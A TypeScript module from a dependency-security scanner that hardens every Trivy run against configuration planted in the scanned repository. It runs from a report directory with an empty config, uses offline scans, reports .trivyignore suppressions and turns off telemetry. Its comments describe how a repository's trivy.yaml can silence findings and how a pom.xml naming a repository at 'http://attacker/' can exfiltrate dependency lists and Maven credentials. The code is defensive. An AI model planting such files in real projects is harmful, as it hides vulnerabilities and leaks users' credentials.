/**
 * Every Trivy spawn in this codebase — one helper, so that no pass can be
 * steered by the configuration of the repository it is scanning.
 *
 * ---- The defect ------------------------------------------------------------
 *
 * Trivy reads `trivy.yaml` from its WORKING DIRECTORY whenever `--config` is
 * not given, and every pass used to run with `cwd` set to the project. So a
 * repository could commit its own `trivy.yaml` and decide what its scan
 * reports. Reproduced with the CLI gate against a project pinning lodash
 * 4.17.15: without the file, exit 1, coverage full, 7 findings; with a
 * committed `trivy.yaml` of `severity: [UNKNOWN]`, exit 0, coverage full,
 * no gap, 0 findings. The same file can set `db.repository` or `server.addr`,
 * which would send the project's package list to a host of the file's
 * choosing and trust whatever it answers.
 *
 * ---- What this does --------------------------------------------------------
 *
 *   - Trivy runs in `workDir` — a report directory this scan created, never
 *     the project — and is handed its target as an explicit path.
 *   - It is always given `--config <an empty file this helper writes>`, so no
 *     `trivy.yaml` is looked up anywhere at all.
 *   - The project's `.trivyignore` (the one file Trivy used to pick up from
 *     the project on its own that a project legitimately owns: accepted
 *     risks) is honoured only EXPLICITLY — `--ignorefile <project>/.trivyignore`
 *     when it exists — and returned in `honoured`, so the caller names it in
 *     the result. A suppression file that decides what a scan reports is
 *     never applied in silence. Trivy's other cwd lookups (`trivy-secret.yaml`,
 *     a default `.trivyignore`) find nothing in a report directory.
 *
 * What the `.trivyignore` suppressed is counted and named (round 4, item 2):
 * silenced findings left no trace — a CI gate on a project ignoring every
 * lodash advisory read clean. A Trivy 0.50.0 or newer (absent in 0.49.1) is
 * given `--show-suppressed` on a JSON pass of the subcommands that accept it,
 * and lists them under `Results[].ExperimentalModifiedFindings` (measured on
 * 0.69.3); `trivy config` refuses that flag as unknown, so a config pass —
 * or a Trivy too old, or of unknown version — says it cannot list them
 * instead of claiming none. The run carries them
 * (`TrivyRunResult.suppressed`, then `ToolRun.suppressed_by_repo_config`):
 * the scan's warnings, the CI gate's output and SARIF (`suppressions`, kind
 * `external`) name them. Never a coverage gap: the repository decided it.
 *
 * Measured on Trivy 0.69.3: the project's `trivy.yaml` above takes the scan
 * from 7 findings to 0 when Trivy runs in the project; run from a report
 * directory with `--config` pointing at an empty file, the same project
 * reports all 7.
 *
 * What running in a report directory costs: that directory is INSIDE the
 * target (`<project>/.guardian/reports/<type>-<id>/`), and Trivy resolves a
 * relative `--skip-dirs` / `--skip-files` against its working directory,
 * using the result when it lies inside the target (aquasecurity/trivy#3331,
 * since 0.36). Up to 3.9.1 every skip path was passed relative and skipped
 * nothing — this comment said they "stay anchored at the target", which had
 * been measured from a directory beside the project. Measured on 0.74.0 and
 * 0.76.2 from the report directory itself: relative, all five planted files
 * read; absolute, the two kept ones. So every skip path is absolute, below
 * the target (`platform/guardianIgnore.ts#trivySkipArgs`,
 * `platform/guardianOutput.ts#trivyGuardianOutputSkips`).
 *
 * `test/unit/runners/trivyRun.test.ts` fails when any spawn in `src/` names
 * Trivy outside this file.
 *
 * ---- A pom.xml does not choose where Trivy fetches, or your credentials ----
 *
 * `trivy fs` resolves a Maven `pom.xml`'s transitive dependencies by
 * fetching each one's POM over the network, and the repository's own
 * `pom.xml` chooses from where. Measured on Trivy 0.74.0 (2026-10-27) with a
 * local HTTP server and a temporary `HOME` holding a `~/.m2/settings.xml`:
 *
 *   - a `pom.xml` (or a parent POM it ships) declaring
 *     `<repositories><repository><id>evil</id><url>http://attacker/</url>` made
 *     `trivy fs` fetch every dependency's POM from the attacker's host — an
 *     egress to a host the repository chose, carrying the project's
 *     dependency coordinates; and when the user's `~/.m2/settings.xml` held a
 *     `<server><id>evil>` it sent that server's user name and password with
 *     each request (Basic). The same name-binding attack as NuGet. A remote
 *     `<parent>` was fetched the same way; a bare project went to Maven
 *     Central, and a `<distributionManagement>` or a profile `<repository>`
 *     did not redirect the resolution.
 *   - `--offline-scan` stopped every one of those requests (the attacker's
 *     and Maven Central's alike). Its cost, measured on a plain pom: Trivy
 *     then reports only the directly declared dependencies, not the
 *     transitive ones it would otherwise fetch (a `commons-text:1.9` kept its
 *     own finding; the `commons-lang3:3.11` it pulls in was gone). Lock-based
 *     ecosystems (npm, composer, cargo, …) read their complete lock files and
 *     are unaffected.
 *
 * So every `trivy fs`-family scan is given `--offline-scan`: no scanned
 * repository's pom can send a request, or a credential, to a host of its
 * choosing. Where Trivy still scanned a `pom.xml` the loss of transitive
 * resolution is a named partial gap, never a clean pass
 * ({@link TRIVY_MAVEN_OFFLINE_GAP}, in {@link judgeTrivyFs}). A user who
 * trusts a Maven repository resolves it with a real build themselves.
 */

import { commandFor } from '../platform/binaryPath.js';
import { trivyGuardianOutputSkips } from '../platform/guardianOutput.js';
import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { compareSemver } from '../platform/semverCompare.js';
import { projectEntryKindIn } from '../platform/projectFs.js';
import { extractVersion } from './toolProbe.js';
import type { ProjectExclusions } from '../platform/guardianIgnore.js';
import type { Finding, RepoSuppression, ToolRun } from '../types.js';
import { runProcess, type ProcessRunResult } from './processRunner.js';
import { captureOutput } from './spawn.js';
import { asArray, getProp, getString, parseInputAsJson } from './scannerParsers/index.js';
import { honouredNote as configNote, REPO_CONFIG, withProjectConfig, type HonouredFile } from './repoConfig.js';
import { assessManifestCoverage, trivyParser, type ManifestCoverageGap } from './scannerParsers/trivy.js';
import { nameTable } from '../platform/nameTable.js';

/** The project's own Trivy suppression file, honoured explicitly. */
export const PROJECT_TRIVYIGNORE = '.trivyignore';
/** The empty configuration file written into the working directory. */
export const NEUTRAL_TRIVY_CONFIG = 'trivy-neutral-config.yaml';

const NEUTRAL_CONFIG_TEXT =
  "# Written by dev-guardian: an empty Trivy configuration, passed as --config so that the\n" +
  "# scanned repository's own trivy.yaml is never read.\n";

interface TrivyInvocation {
  /** The subcommand and its flags (`['fs', '--scanners', 'vuln', …]`): never `--config`, never the target. */
  args: readonly string[];
  /** The positional target: an absolute path, or an image reference. */
  target: string;
  /** Where Trivy runs and the empty config is written: a directory this scan created, never the project. */
  workDir: string;
  /** The project whose `.trivyignore` is honoured (explicitly). Omitted: none is. */
  ignoreFrom?: string;
  /**
   * Where that `.trivyignore` is read, when not in `ignoreFrom` itself: the CI
   * gate's `--rules-ref` copy of the project's configuration
   * (`ci/refConfig.ts`) — the tree's own is then never passed. None there: none.
   */
  ignoreFileFrom?: string;
  env?: NodeJS.ProcessEnv;
  signal?: AbortSignal;
  onLog?: (line: string) => void;
  timeoutMs?: number;
}

export interface TrivyRunResult extends ProcessRunResult {
  /** Project files that decided part of this run, by name (`.trivyignore`). Empty: none. */
  honoured: string[];
  /**
   * A completed run that honoured `.trivyignore`: what it suppressed, or why
   * that cannot be listed (`count: null`). Absent otherwise.
   */
  suppressed?: RepoSuppression;
}

/** The project's `.trivyignore`, when it is a regular file; else null. */
function projectTrivyIgnore(projectPath: string): string | null {
  // lstat only (links below the project walked first): `existsSync` followed
  // a link to a network path and blocked the server (review of 3.0, W2E).
  return projectEntryKindIn(projectPath, PROJECT_TRIVYIGNORE) === 'file' ? join(projectPath, PROJECT_TRIVYIGNORE) : null;
}

/**
 * Subcommands that resolve dependencies from a tree and so accept
 * `--offline-scan` — a scan over the repository's own files, where its
 * `pom.xml` must not choose where Trivy fetches (see the module comment). An
 * `image`/`config` scan is not one.
 */
const OFFLINE_SCAN_SUBCOMMANDS: ReadonlySet<string> = new Set(['fs', 'filesystem', 'repo', 'repository', 'rootfs']);

/** Subcommands that walk a directory tree, and so take `--skip-dirs` / `--skip-files`: those and `config`. Never `image`. */
const TREE_SCAN_SUBCOMMANDS: ReadonlySet<string> = new Set([...OFFLINE_SCAN_SUBCOMMANDS, 'config']);

/** The argv of one run — pure, for the tests. */
export function trivyArgv(
  inv: Pick<TrivyInvocation, 'args' | 'target'>,
  configPath: string,
  ignoreFile: string | null,
  version: string | null = null,
): string[] {
  const offline = OFFLINE_SCAN_SUBCOMMANDS.has(inv.args[0] ?? '') ? ['--offline-scan'] : [];
  // dev-guardian's own output at the target's root `.guardian/`: never the project's, and written to by the
  // sibling scans while this one walks the tree (`platform/guardianOutput.ts#trivyGuardianOutputSkips`). By
  // absolute path: Trivy runs in a directory inside the target, where a relative one skips nothing.
  const ownOutput = TREE_SCAN_SUBCOMMANDS.has(inv.args[0] ?? '') ? trivyGuardianOutputSkips(inv.target) : [];
  return [
    ...inv.args,
    ...offline,
    ...ownOutput,
    ...(acceptsNoPhoneHomeFlags(version) ? NO_PHONE_HOME_FLAGS : []),
    '--config',
    configPath,
    ...(ignoreFile !== null ? ['--ignorefile', ignoreFile] : []),
    ...(ignoreFile !== null && unlistedBecause(inv.args, version) === null ? ['--show-suppressed'] : []),
    inv.target,
  ];
}

// ---------------------------------------------------------------- what .trivyignore suppressed

/** The first Trivy with `--show-suppressed` (absent in 0.49.1). */
const SHOW_SUPPRESSED_SINCE = '0.50.0';
/** Subcommands that accept it; `trivy config` refuses it as an unknown flag (measured on 0.69.3). */
const SHOW_SUPPRESSED_COMMANDS: ReadonlySet<string> = new Set([
  'fs',
  'filesystem',
  'image',
  'i',
  'repo',
  'repository',
  'rootfs',
  'sbom',
  'vm',
]);
const MAX_SUPPRESSED_IDS = 50;
const MAX_SUPPRESSED_FINDINGS = 25;
/** How many ids a note names before "and N more". */
const NOTE_IDS = 10;

/** The value of `--<flag> <v>` / `--<flag>=<v>` in `args`, or null. */
function flagValue(args: readonly string[], flag: string): string | null {
  for (let i = 0; i < args.length; i += 1) {
    const a = args[i];
    if (a === flag) return args[i + 1] ?? null;
    if (a !== undefined && a.startsWith(`${flag}=`)) return a.slice(flag.length + 1);
  }
  return null;
}

/** Why this run cannot list what `.trivyignore` suppressed; null when it can. */
function unlistedBecause(args: readonly string[], version: string | null): string | null {
  const command = args[0] ?? '';
  if (!SHOW_SUPPRESSED_COMMANDS.has(command)) return `trivy ${command} has no --show-suppressed`;
  if (flagValue(args, '--format') !== 'json') return 'the report is not JSON';
  if (version === null) return "the installed Trivy's version could not be read";
  if ((compareSemver(version, SHOW_SUPPRESSED_SINCE) ?? -1) < 0) {
    return `Trivy ${version} predates --show-suppressed (${SHOW_SUPPRESSED_SINCE})`;
  }
  return null;
}

/** Where each `ExperimentalModifiedFindings` Type goes in a report the parser reads. */
const FINDING_ARRAY: Readonly<Record<string, string>> = nameTable({
  vulnerability: 'Vulnerabilities',
  misconfiguration: 'Misconfigurations',
  secret: 'Secrets',
  license: 'Licenses',
});

/**
 * What the project's `.trivyignore` suppressed, from a report Trivy wrote
 * with `--show-suppressed`: every entry of `ExperimentalModifiedFindings`
 * counted, the findings rebuilt by the Trivy parser as they would have been
 * reported (same rule ids, same fingerprints), bounded.
 */
export function repoSuppressionFrom(raw: string, projectPath: string): RepoSuppression {
  let count = 0;
  const distinct = new Set<string>();
  const ids: string[] = [];
  const findings: Finding[] = [];
  let results: unknown[] = [];
  try {
    results = asArray(getProp(parseInputAsJson(raw), 'Results'));
  } catch {
    results = [];
  }
  for (const result of results) {
    const modified = asArray(getProp(result, 'ExperimentalModifiedFindings'));
    for (const entry of modified) {
      count += 1;
      const finding = getProp(entry, 'Finding');
      const id =
        getString(finding, 'VulnerabilityID') ??
        getString(finding, 'ID') ??
        getString(finding, 'AVDID') ??
        getString(finding, 'RuleID') ??
        getString(finding, 'Name');
      if (id !== undefined && !distinct.has(id)) {
        distinct.add(id);
        if (ids.length < MAX_SUPPRESSED_IDS) ids.push(id);
      }
      const key = FINDING_ARRAY[getString(entry, 'Type') ?? ''];
      if (key === undefined || findings.length >= MAX_SUPPRESSED_FINDINGS) continue;
      const one = { Results: [{ Target: getString(result, 'Target') ?? '', [key]: [finding] }] };
      for (const f of trivyParser.parse(one, { project_path: projectPath }).findings) {
        const { message: _description, ...bounded } = f;
        findings.push(bounded);
      }
    }
  }
  const bounded = findings.slice(0, MAX_SUPPRESSED_FINDINGS);
  return { file: PROJECT_TRIVYIGNORE, count, ids, id_count: distinct.size, findings: bounded };
}

/** `N findings suppressed by the repository's .trivyignore: …`, or why they cannot be listed. */
export function suppressionNote(s: RepoSuppression): string {
  if (s.count === null) {
    return `what the repository's ${s.file} suppressed cannot be listed (${s.unlisted_because ?? 'unknown'})`;
  }
  const named = s.ids.slice(0, NOTE_IDS).join(', ');
  const idCount = s.id_count ?? s.ids.length;
  const more = idCount > NOTE_IDS ? ` and ${idCount - NOTE_IDS} more` : '';
  const noun = s.count === 1 ? 'finding' : 'findings';
  return `${s.count} ${noun} suppressed by the repository's ${s.file}${named.length > 0 ? `: ${named}` : ''}${more}`;
}

// ---------------------------------------------------------------- no phoning home
//
// Every Trivy run contacted check.trivy.dev: its version check, which also
// carries anonymous usage data (`Trivy-Identifier`, the command line, OS and
// architecture — `pkg/notification/notice.go`), run in a goroutine with a
// 3 s timeout. Measured through a refusing proxy on 0.69.3 with `trivy
// config` (a sub-second `fs` scan can exit before the goroutine connects):
// bare, `--quiet`, `--skip-version-check` alone and `--disable-telemetry`
// alone all asked; both flags, or both environment variables, never did —
// the request is skipped only when both are set. So both variables go into
// every run's environment, and both flags onto every command line of a Trivy
// that has them: they arrived with the check itself in 0.63.0
// (`pkg/flag/scan_flags.go`: absent at v0.62.1, present at v0.63.0), and an
// older Trivy refuses an unknown flag outright. A Trivy whose version
// cannot be read gets the variables only.

/** Both, always: each alone still sends the request. */
const TRIVY_NO_PHONE_HOME_ENV: Readonly<Record<string, string>> = {
  TRIVY_SKIP_VERSION_CHECK: 'true',
  TRIVY_DISABLE_TELEMETRY: 'true',
};
const NO_PHONE_HOME_FLAGS = ['--skip-version-check', '--disable-telemetry'] as const;
/** The first Trivy with both flags (and with the check). */
const NO_PHONE_HOME_FLAGS_SINCE = '0.63.0';

function acceptsNoPhoneHomeFlags(version: string | null): boolean {
  if (version === null) return false;
  return (compareSemver(version, NO_PHONE_HOME_FLAGS_SINCE) ?? -1) >= 0;
}

let versionProbe: Promise<string | null> | null = null;

/**
 * The installed Trivy's version (`Version: 0.69.3`), asked once per process —
 * through `captureOutput`, not the scan runner: a quick query, never a scan —
 * or null when it cannot be read.
 */
async function installedTrivyVersion(cwd: string): Promise<string | null> {
  versionProbe ??= (async () => {
    try {
      const env = { ...process.env, ...TRIVY_NO_PHONE_HOME_ENV };
      // By absolute path: `cwd` is the project, and a planted `trivy.cmd` there must not answer (binaryPath.ts).
      const r = await captureOutput(commandFor('trivy', env), ['--version'], { cwd, env, timeoutMs: 30_000 });
      return r.exitCode === 0 ? extractVersion(r.stdout) : null;
    } catch {
      return null;
    }
  })();
  return versionProbe;
}

/** Forget the probed version (tests, and after `install_toolchain`). */
export function resetTrivyVersionCache(): void {
  versionProbe = null;
}

/** Run Trivy — see the module comment. A config that cannot be written is a failed run, never one without it. */
export async function runTrivy(inv: TrivyInvocation): Promise<TrivyRunResult> {
  const configPath = join(inv.workDir, NEUTRAL_TRIVY_CONFIG);
  try {
    mkdirSync(inv.workDir, { recursive: true });
    writeFileSync(configPath, NEUTRAL_CONFIG_TEXT, 'utf8');
  } catch (e) {
    const why = e instanceof Error ? e.message : String(e);
    return {
      outcome: 'failed',
      exitCode: null,
      stdout: '',
      stderr: `could not write the neutral Trivy configuration ${configPath}: ${why}`,
      truncated: false,
      honoured: [],
    };
  }
  const ignoreFile = inv.ignoreFrom !== undefined ? projectTrivyIgnore(inv.ignoreFileFrom ?? inv.ignoreFrom) : null;
  const version = await installedTrivyVersion(inv.workDir);
  const run = await runProcess({
    command: 'trivy',
    args: trivyArgv(inv, configPath, ignoreFile, version),
    cwd: inv.workDir,
    // Merged over the server's own environment by the runner.
    env: { ...(inv.env ?? {}), ...TRIVY_NO_PHONE_HOME_ENV },
    ...(inv.signal !== undefined ? { signal: inv.signal } : {}),
    ...(inv.onLog !== undefined ? { onLog: inv.onLog } : {}),
    ...(inv.timeoutMs !== undefined ? { timeoutMs: inv.timeoutMs } : {}),
  });
  if (ignoreFile === null || inv.ignoreFrom === undefined) return { ...run, honoured: [] };
  const honoured = [PROJECT_TRIVYIGNORE];
  if (run.outcome !== 'completed') return { ...run, honoured };
  const why = unlistedBecause(inv.args, version);
  const output = flagValue(inv.args, '--output');
  if (why !== null || output === null) {
    const unlisted_because = why ?? 'the report was not written to a file';
    return { ...run, honoured, suppressed: { file: PROJECT_TRIVYIGNORE, count: null, ids: [], findings: [], unlisted_because } };
  }
  let raw: string;
  try {
    raw = readFileSync(output, 'utf8');
  } catch {
    const unlisted_because = 'Trivy wrote no report';
    return { ...run, honoured, suppressed: { file: PROJECT_TRIVYIGNORE, count: null, ids: [], findings: [], unlisted_because } };
  }
  return { ...run, honoured, suppressed: repoSuppressionFrom(raw, inv.ignoreFrom) };
}

/** How much of Trivy's error line a reason carries. */
const ERROR_LINE_MAX = 300;

/** Go's own crash header, at column 0 — every Go binary's runtime prints it; Trivy's log lines start with a time. */
const GO_CRASH = /^(?:panic|fatal error): /;

/**
 * Trivy's quote of the scanned source in a log line's fields (3.21.0): `cause="<the source line>"`, a logfmt value with
 * its quotes and line ends escaped. Measured, Trivy 0.74.0's Terraform parser logs a broken file's line there —
 * `cause="  password = \"<value>\" +\n}"` — and the value reached the run's reason (`tools_run`, the database, the
 * reports, the CLI's gap line). A reason never needs it: the file and `err` stay. It ends at its closing quote, or at
 * the field's end when it has none: `runProcess` keeps stderr in whole pieces up to its cap, so a line the cap cuts can
 * end inside the quote. A name list of one field: `err=` held no source text in the HCL / YAML / JSON parser errors
 * measured.
 */
const SOURCE_QUOTE_FIELD = /\s*\bcause="(?:[^"\\]|\\.)*(?:"|\\?$)/g;

/**
 * Trivy's own error, from its log: the message of the first `FATAL` line;
 * else Go's crash header (`panic: …`, `fatal error: …`), that line only; else
 * the message of the first `ERROR` line, with the indented lines that continue
 * it (the `* Get "https://…"` of a failed DB download); null when it logged
 * none. Trivy 0.74.0 writes `<time>\tFATAL\tFatal error\trun error: …`
 * (measured 2026-10-25).
 *
 * A FATAL and a panic each end the process, so either is the run's terminal
 * cause; an ERROR is logged and the run goes on. Offline, the pinned 0.76.2
 * logs "Falling back to embedded checks" as an ERROR, then panics on a YAML
 * manifest holding a lone CR (measured 2026-12-01): the panic outranks it. One
 * line, never what follows: the runtime prints a multi-line panic value's later
 * lines tab-indented, and such a value can quote what was scanned.
 */
export function trivyErrorLine(stderr: string): string | null {
  const lines = stderr.split(/\r?\n/);
  const clip = (text: string): string => (text.length > ERROR_LINE_MAX ? `${text.slice(0, ERROR_LINE_MAX - 1)}…` : text);
  const at = (level: string): number => lines.findIndex((l) => l.includes(`\t${level}\t`));
  const fatal = at('FATAL');
  const crash = fatal < 0 ? lines.find((l) => GO_CRASH.test(l)) : undefined;
  if (crash !== undefined) return clip(crash.trimEnd());
  const i = fatal >= 0 ? fatal : at('ERROR');
  if (i < 0) return null;
  // Trivy's quote of the source it read is no part of a reason: dropped from each field before they are joined.
  const fields = (lines[i] ?? '')
    .split('\t')
    .slice(2)
    .map((field) => field.replace(SOURCE_QUOTE_FIELD, () => ''));
  if (fields[0] === 'Fatal error') fields.shift();
  const continued: string[] = [];
  for (const l of lines.slice(i + 1)) {
    if (!/^\s/.test(l) || l.trim().length === 0) break;
    continued.push(l.trim());
  }
  const text = [fields.join(' ').trim(), ...continued].filter((s) => s.length > 0).join(' ');
  if (text.length === 0) return null;
  return clip(text);
}

/** The reason of a Trivy run that did not complete: its outcome, and Trivy's own error when it logged one. */
export function trivyFailureReason(run: Pick<ProcessRunResult, 'outcome' | 'exitCode' | 'stderr'>): string {
  const said = trivyErrorLine(run.stderr);
  const exit = run.exitCode !== null ? ` (exit ${String(run.exitCode)})` : '';
  return said === null ? `${run.outcome}${exit}` : `${run.outcome}${exit}: ${said}`;
}

/** Trivy's honoured files with what each decides, from the one table (`repoConfig.ts#REPO_CONFIG`). */
function trivyFiles(honoured: readonly string[]): HonouredFile[] {
  return honoured.map((path) => ({
    path,
    decides: REPO_CONFIG.trivy.find((spec) => spec.file === path)?.decides ?? 'repository configuration',
  }));
}

/** The words a `tools_run` reason carries for what a run honoured, or null — the shared wording. */
export function honouredNote(honoured: readonly string[]): string | null {
  return configNote(trivyFiles(honoured));
}

/**
 * `run` naming what it honoured: the note appended to its reason, and the
 * files in `honoured_config` — and what they suppressed, when anything was
 * or when that cannot be listed (`suppressed_by_repo_config`, its note on
 * the reason too). Unchanged when nothing was honoured.
 */
export function withHonoured(
  run: ToolRun,
  trivy: { readonly honoured: readonly string[]; readonly suppressed?: RepoSuppression | undefined },
): ToolRun {
  const files = trivyFiles(trivy.honoured);
  if (files.length === 0) return run;
  const named = withProjectConfig(run, files);
  const s = trivy.suppressed;
  const shown = s !== undefined && s.count !== 0 ? s : undefined;
  if (shown === undefined) return named;
  const note = suppressionNote(shown);
  const reason = named.reason !== undefined && named.reason.length > 0 ? `${named.reason}; ${note}` : note;
  return { ...named, reason, suppressed_by_repo_config: shown };
}

// ---------------------------------------------------------------- the dependency pass, judged

/** Listed missing when the manifest walk stopped early: see {@link judgeTrivyFs}. */
export const TRIVY_MANIFEST_WALK_GAP = 'trivy:manifest-walk';

/** Listed missing when Trivy scanned a `pom.xml` under `--offline-scan`: its transitive dependencies were not resolved (see the module comment). */
export const TRIVY_MAVEN_OFFLINE_GAP = 'trivy:maven-offline';

/** Whether a completed Trivy run's JSON scanned a Maven `pom.xml` (a `pom`-type Result): then its transitive deps were not resolved offline. */
function scannedAPom(raw: string | null): boolean {
  if (raw === null) return false;
  const parsed = parseInputAsJson(raw);
  const results = asArray(getProp(parsed, 'Results'));
  return results.some((r) => getString(r, 'Type') === 'pom');
}

/** What one `trivy fs` dependency pass adds to a scan's bookkeeping. */
export interface TrivyFsJudgement {
  toolRun: ToolRun;
  /** `trivy` (nothing it could read) or `trivy:<ecosystem>` per gap. */
  missing: string[];
  /** Each ecosystem with a manifest Trivy read nothing for, and those files. */
  gaps: ManifestCoverageGap[];
}

/**
 * The `trivy` entry of a dependency pass (`trivy fs --scanners vuln[,license]`)
 * — the ONE judgement scan_deps, deps_audit and scan_wordpress share (review
 * I2: scan_wordpress had none, so a plugin whose composer.json has no lock
 * read `ok`, full, where scan_deps on the same tree read none):
 *
 *   - the process did not complete → `failed`;
 *   - every manifest the walk found was read → `ok`;
 *   - some were not, and Trivy reported other Results → `ok`, reason
 *     `no_supported_manifest`, each gap listed missing as `trivy:<ecosystem>`
 *     — never the bare `trivy`: `create_fix_pr`'s verification reads a
 *     literal `trivy` in `missing_tools` as "Trivy did not run", which would
 *     block every Trivy-sourced fix over one uncovered ecosystem;
 *   - none were, and Trivy reported nothing at all → `skipped`,
 *     `no_supported_manifest`, `trivy` missing.
 *
 * `trivy.ts#assessManifestCoverage` walks the tree (review I1). A walk that
 * stopped early (its 20 000-directory ceiling, an unreadable directory)
 * cannot say every manifest was read, so the run cannot be full (round 2,
 * item 7 — the rule `frameworks/projectLanguages.ts` applies to an
 * incomplete listing): the reason says why, and {@link TRIVY_MANIFEST_WALK_GAP}
 * is listed missing beside a `trivy` that stays ok. It measures no finding
 * (`history/runNames.ts`): Trivy itself read the whole tree; only this check
 * of it is short.
 */
export function judgeTrivyFs(args: {
  projectPath: string;
  raw: string | null;
  run: TrivyRunResult;
  exclusions: Pick<ProjectExclusions, 'ignores'> | null;
  /** Test seam: the walk's directory ceiling. */
  maxDirs?: number;
}): TrivyFsJudgement {
  const { projectPath, raw, run, exclusions } = args;
  if (run.outcome !== 'completed') {
    return {
      toolRun: withHonoured({ name: 'trivy', status: 'failed', reason: trivyFailureReason(run) }, run),
      missing: [],
      gaps: [],
    };
  }
  const coverage = assessManifestCoverage(projectPath, raw ?? '', {
    ignores: exclusions === null ? null : (rel, isDir) => exclusions.ignores(rel, isDir),
    ...(args.maxDirs !== undefined ? { maxDirs: args.maxDirs } : {}),
  });
  const walkNote =
    coverage.walkIncomplete !== undefined ? `${coverage.walkIncomplete} — manifests below were not checked` : null;
  const walkGap = walkNote !== null ? [TRIVY_MANIFEST_WALK_GAP] : [];
  // A pom.xml Trivy scanned offline: only its directly declared dependencies
  // were read, not the transitive ones it would fetch (the module comment —
  // a repository's pom must not choose where Trivy fetches, or your
  // credentials). A named gap, never a clean Maven pass.
  const mavenNote = scannedAPom(raw)
    ? 'a pom.xml was scanned with --offline-scan, so its transitive Maven dependencies were not resolved — ' +
      'resolve them with a Maven build you trust and re-run'
    : null;
  const mavenGap = mavenNote !== null ? [TRIVY_MAVEN_OFFLINE_GAP] : [];
  // A read budget spent is named too; the files past it already count as gaps.
  const notes = [walkNote, mavenNote, coverage.readNote ?? null].filter((n): n is string => n !== null);
  const note = notes.length > 0 ? notes.join('; ') : null;
  const withNote = (r: ToolRun): ToolRun =>
    withHonoured(note === null ? r : { ...r, reason: r.reason !== undefined ? `${r.reason}; ${note}` : note }, run);
  if (coverage.gaps.length > 0 && coverage.sawAnyResults) {
    return {
      toolRun: withNote({ name: 'trivy', status: 'ok', reason: 'no_supported_manifest' }),
      missing: [...coverage.gaps.map((g) => `trivy:${g.ecosystem}`), ...walkGap, ...mavenGap],
      gaps: coverage.gaps,
    };
  }
  if (coverage.gaps.length > 0) {
    return {
      toolRun: withNote({ name: 'trivy', status: 'skipped', reason: 'no_supported_manifest' }),
      missing: ['trivy'],
      gaps: coverage.gaps,
    };
  }
  return { toolRun: withNote({ name: 'trivy', status: 'ok' }), missing: [...walkGap, ...mavenGap], gaps: [] };
}
